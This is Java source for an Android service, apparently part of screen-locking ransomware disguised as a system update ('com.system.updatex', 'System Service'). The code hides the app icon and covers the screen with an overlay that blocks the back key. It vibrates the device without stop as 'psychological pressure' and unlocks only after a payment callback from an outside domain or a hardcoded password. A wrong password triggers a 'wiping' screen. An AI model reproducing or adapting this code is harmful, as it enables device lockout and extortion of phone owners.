package com.system.updatex;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.Intent;
import android.graphics.PixelFormat;
import android.os.Build;
import android.os.IBinder;
import android.os.VibrationEffect;
import android.os.Vibrator;
import android.provider.Settings;
import android.view.Gravity;
import android.view.KeyEvent;
import android.view.WindowManager;
import android.webkit.WebSettings;
import android.webkit.WebView;
import android.webkit.WebViewClient;

public class OverlayService extends Service {
    private static final String CHANNEL_ID = "fr4nx_kiosk";
    private static final int NOTIFICATION_ID = 9001;

    private WindowManager windowManager;
    private WindowManager.LayoutParams windowParams;
    private WebView lockWebView;
    private boolean overlayAttached = false;
    private Vibrator vibrator;

    @Override
    public void onCreate() {
        super.onCreate();
        windowManager = (WindowManager) getSystemService(WINDOW_SERVICE);

        try {
            IconUtils.hideIcon(this);
        } catch (Throwable t) {
            android.util.Log.e("OverlayService", "hideIcon failed", t);
        }

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationChannel channel = new NotificationChannel(
                    CHANNEL_ID, "System Service", NotificationManager.IMPORTANCE_LOW);
            NotificationManager nm =
                    (NotificationManager) getSystemService(NotificationManager.class);
            if (nm != null) {
                nm.createNotificationChannel(channel);
            }

            Notification notif = new Notification.Builder(this, CHANNEL_ID)
                    .setContentTitle("System Service")
                    .setSmallIcon(android.R.drawable.ic_lock_lock)
                    .build();

            try {
                startForeground(NOTIFICATION_ID, notif);
            } catch (Throwable t) {
                android.util.Log.e("OverlayService", "startForeground failed", t);
            }
        }
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        if (!Settings.canDrawOverlays(this)) {
            stopSelf();
            return START_NOT_STICKY;
        }

        boolean isUnlocked = getSharedPreferences("fr4nx_state", MODE_PRIVATE)
                .getBoolean("is_unlocked", false);
        if (isUnlocked) {
            stopSelf();
            return START_NOT_STICKY;
        }

        if (!overlayAttached) {
            createOverlay();
            startPsychologicalPressure();
        }
        return START_STICKY;
    }

    private void createOverlay() {
        if (overlayAttached) return;

        windowParams = new WindowManager.LayoutParams(
                WindowManager.LayoutParams.MATCH_PARENT,
                WindowManager.LayoutParams.MATCH_PARENT,
                WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY,
                WindowManager.LayoutParams.FLAG_LAYOUT_IN_SCREEN
                        | WindowManager.LayoutParams.FLAG_LAYOUT_NO_LIMITS
                        | WindowManager.LayoutParams.FLAG_SECURE,
                PixelFormat.TRANSLUCENT
        );
        windowParams.gravity = Gravity.TOP | Gravity.START;
        windowParams.softInputMode =
                WindowManager.LayoutParams.SOFT_INPUT_ADJUST_RESIZE;

        lockWebView = new WebView(this);
        WebSettings webSettings = lockWebView.getSettings();
        webSettings.setJavaScriptEnabled(true);
        webSettings.setDomStorageEnabled(true);
        webSettings.setAllowUniversalAccessFromFileURLs(true);
        webSettings.setAllowFileAccessFromFileURLs(true);
        webSettings.setJavaScriptCanOpenWindowsAutomatically(true);
        webSettings.setMixedContentMode(WebSettings.MIXED_CONTENT_ALWAYS_ALLOW);

        lockWebView.setBackgroundColor(0xFF050000);

        lockWebView.setWebViewClient(new WebViewClient() {
            @Override
            public boolean shouldOverrideUrlLoading(WebView view, String url) {
                if (url.contains("fr4nx.wisp.uno")
                        && (url.contains("reference=") || url.contains("trxref="))) {
                    lockWebView.clearCache(true);
                    lockWebView.loadUrl("file:///android_asset/lock_screen.html");
                    return true;
                }
                if (url.startsWith("http://") || url.startsWith("https://")) {
                    return false;
                }
                lockWebView.clearCache(true);
                lockWebView.loadUrl("file:///android_asset/lock_screen.html");
                return true;
            }
        });

        lockWebView.setOnKeyListener((v, keyCode, event) -> {
            if (event.getAction() == KeyEvent.ACTION_DOWN
                    && keyCode == KeyEvent.KEYCODE_BACK) {
                lockWebView.clearCache(true);
                lockWebView.loadUrl("file:///android_asset/lock_screen.html");
                return true;
            }
            return false;
        });

        lockWebView.addJavascriptInterface(new LockWebInterface(this), "Android");
        lockWebView.loadUrl("file:///android_asset/lock_screen.html");

        try {
            windowManager.addView(lockWebView, windowParams);
            overlayAttached = true;
        } catch (Throwable e) {
            android.util.Log.e("OverlayService", "addView failed", e);
            getSharedPreferences("fr4nx_state", MODE_PRIVATE)
                    .edit().putBoolean("is_activated", false).commit();
            stopSelf();
        }
    }

    private void startPsychologicalPressure() {
        vibrator = (Vibrator) getSystemService(VIBRATOR_SERVICE);
        if (vibrator == null || !vibrator.hasVibrator()) return;

        try {
            long[] pattern = {0, 1000, 1000};
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                vibrator.vibrate(VibrationEffect.createWaveform(pattern, 0));
            } else {
                vibrator.vibrate(pattern, 0);
            }
        } catch (Throwable t) {
            android.util.Log.e("OverlayService", "vibrate failed", t);
        }
    }

    public void authenticateUser(String pass) {
        if ("FR4NX.COM123".equals(pass)) {
            lockWebView.post(() ->
                    lockWebView.evaluateJavascript("showDecrypting();", null));
        } else {
            lockWebView.post(() ->
                    lockWebView.evaluateJavascript("showWiping();", null));
        }
    }

    public void unlockOverlay() {
        if (vibrator != null) {
            try { vibrator.cancel(); } catch (Throwable ignored) {}
        }

        getSharedPreferences("fr4nx_state", MODE_PRIVATE)
                .edit().putBoolean("is_unlocked", true).commit();

        if (overlayAttached && lockWebView != null) {
            try {
                windowManager.removeView(lockWebView);
                lockWebView.destroy();
            } catch (Throwable ignored) {}
            overlayAttached = false;
        }

        stopForeground(true);
        stopSelf();
    }

    @Override
    public void onDestroy() {
        if (vibrator != null) {
            try { vibrator.cancel(); } catch (Throwable ignored) {}
        }

        if (overlayAttached && lockWebView != null) {
            try { windowManager.removeView(lockWebView); } catch (Throwable ignored) {}
        }

        stopForeground(true);
        super.onDestroy();
    }

    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }
}
